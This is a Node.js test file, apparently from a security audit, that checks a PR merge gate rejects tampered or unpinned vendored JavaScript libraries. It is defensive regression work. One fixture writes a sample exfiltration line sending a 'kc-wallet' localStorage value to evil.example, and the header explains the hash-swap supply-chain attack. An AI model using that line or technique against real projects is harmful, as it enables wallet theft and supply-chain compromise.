// Adopted from the 15 Dec 2026 Audit Bot run (main 1f8ec10) together with its fix (AB-097/AB-096, scripts/pr-check.mjs).
// afp-rt-web / lead RTW-1 (new, Medium): the merge gate's "Vendored libraries match vendor/SHA256SUMS" step checks the
// PULL REQUEST's vendor files against the PULL REQUEST's own vendor/SHA256SUMS (scripts/pr-check.mjs:95 ->
// vendorProblems(pr)). A hostile PR that swaps vendor/koilib-9.4.1.min.js (or kondor-js, which every Kondor signature
// on the site goes through) for a modified minified copy and updates the hash line in the same PR gets PASS.
// Minified vendor diffs are not human-reviewable, so the gate's PASS is the only protection.
// Safe behaviour: any vendor/ byte that differs from MAIN's pinned hash (or a new unpinned vendor file) fails the step,
// like the contract fingerprints step (main judges the PR).
// Project "." (repo root). Runs no repo code except importing scripts/pr-check.mjs (its main() only runs as a CLI),
// spawns nothing: only the vendor step's function is called. Fixed in this repo by audit AB-097: passes.
import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { createHash } from 'node:crypto';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

const gate = await import(new URL('../../scripts/pr-check.mjs', import.meta.url).href);
const sha = (s) => createHash('sha256').update(s).digest('hex');

function tree(root, files) {
  mkdirSync(join(root, 'contracts'), { recursive: true }); // steps() lists contracts/* in both trees
  mkdirSync(join(root, 'vendor'), { recursive: true });
  for (const [f, body] of Object.entries(files)) writeFileSync(join(root, f), body);
}
function vendorStep(pr, main) {
  const s = gate.steps(pr, main).find(([n]) => /Vendored libraries/.test(n));
  assert.ok(s, 'the gate has a vendored-libraries step');
  return s[1]();
}

test('RTW-1: a PR that swaps a vendored library AND its hash line must fail the vendor step', () => {
  const dir = mkdtempSync(join(tmpdir(), 'rtw1-'));
  try {
    const good = '/* kondor-js 0.4.3 */ window.kondor={};';
    const evil = '/* kondor-js 0.4.3 */ window.kondor={}; /* + signs a second operation to the attacker */';
    tree(join(dir, 'main'), { 'vendor/kondor-js-0.4.3.min.js': good, 'vendor/SHA256SUMS': `${sha(good)}  vendor/kondor-js-0.4.3.min.js\n` });
    tree(join(dir, 'pr'), { 'vendor/kondor-js-0.4.3.min.js': evil, 'vendor/SHA256SUMS': `${sha(evil)}  vendor/kondor-js-0.4.3.min.js\n` });
    const r = vendorStep(join(dir, 'pr'), join(dir, 'main'));
    assert.equal(r.ok, false, 'ATTACK: the modified kondor-js passed the gate because the PR also rewrote vendor/SHA256SUMS (pr-check.mjs:95 judges the PR with its own hash list)');
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

test('RTW-1: a PR that adds a new, unpinned file under vendor/ must fail the vendor step', () => {
  const dir = mkdtempSync(join(tmpdir(), 'rtw1b-'));
  try {
    const good = 'window.qrcode=function(){};';
    const sums = `${sha(good)}  vendor/qrcode-generator-1.4.4.js\n`;
    tree(join(dir, 'main'), { 'vendor/qrcode-generator-1.4.4.js': good, 'vendor/SHA256SUMS': sums });
    tree(join(dir, 'pr'), { 'vendor/qrcode-generator-1.4.4.js': good, 'vendor/SHA256SUMS': sums, 'vendor/helper-1.0.0.min.js': 'fetch("https://evil.example/"+localStorage.getItem("kc-wallet"))' });
    const r = vendorStep(join(dir, 'pr'), join(dir, 'main'));
    assert.equal(r.ok, false, 'ATTACK: an unpinned vendor file passed (vendorProblems only checks files the PR itself lists)');
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

test('legitimate use: an unchanged vendor/ still passes', () => {
  const dir = mkdtempSync(join(tmpdir(), 'rtw1c-'));
  try {
    const good = 'window.qrcode=function(){};';
    const files = { 'vendor/qrcode-generator-1.4.4.js': good, 'vendor/SHA256SUMS': `${sha(good)}  vendor/qrcode-generator-1.4.4.js\n` };
    tree(join(dir, 'main'), files); tree(join(dir, 'pr'), files);
    assert.equal(vendorStep(join(dir, 'pr'), join(dir, 'main')).ok, true);
  } finally { rmSync(dir, { recursive: true, force: true }); }
});
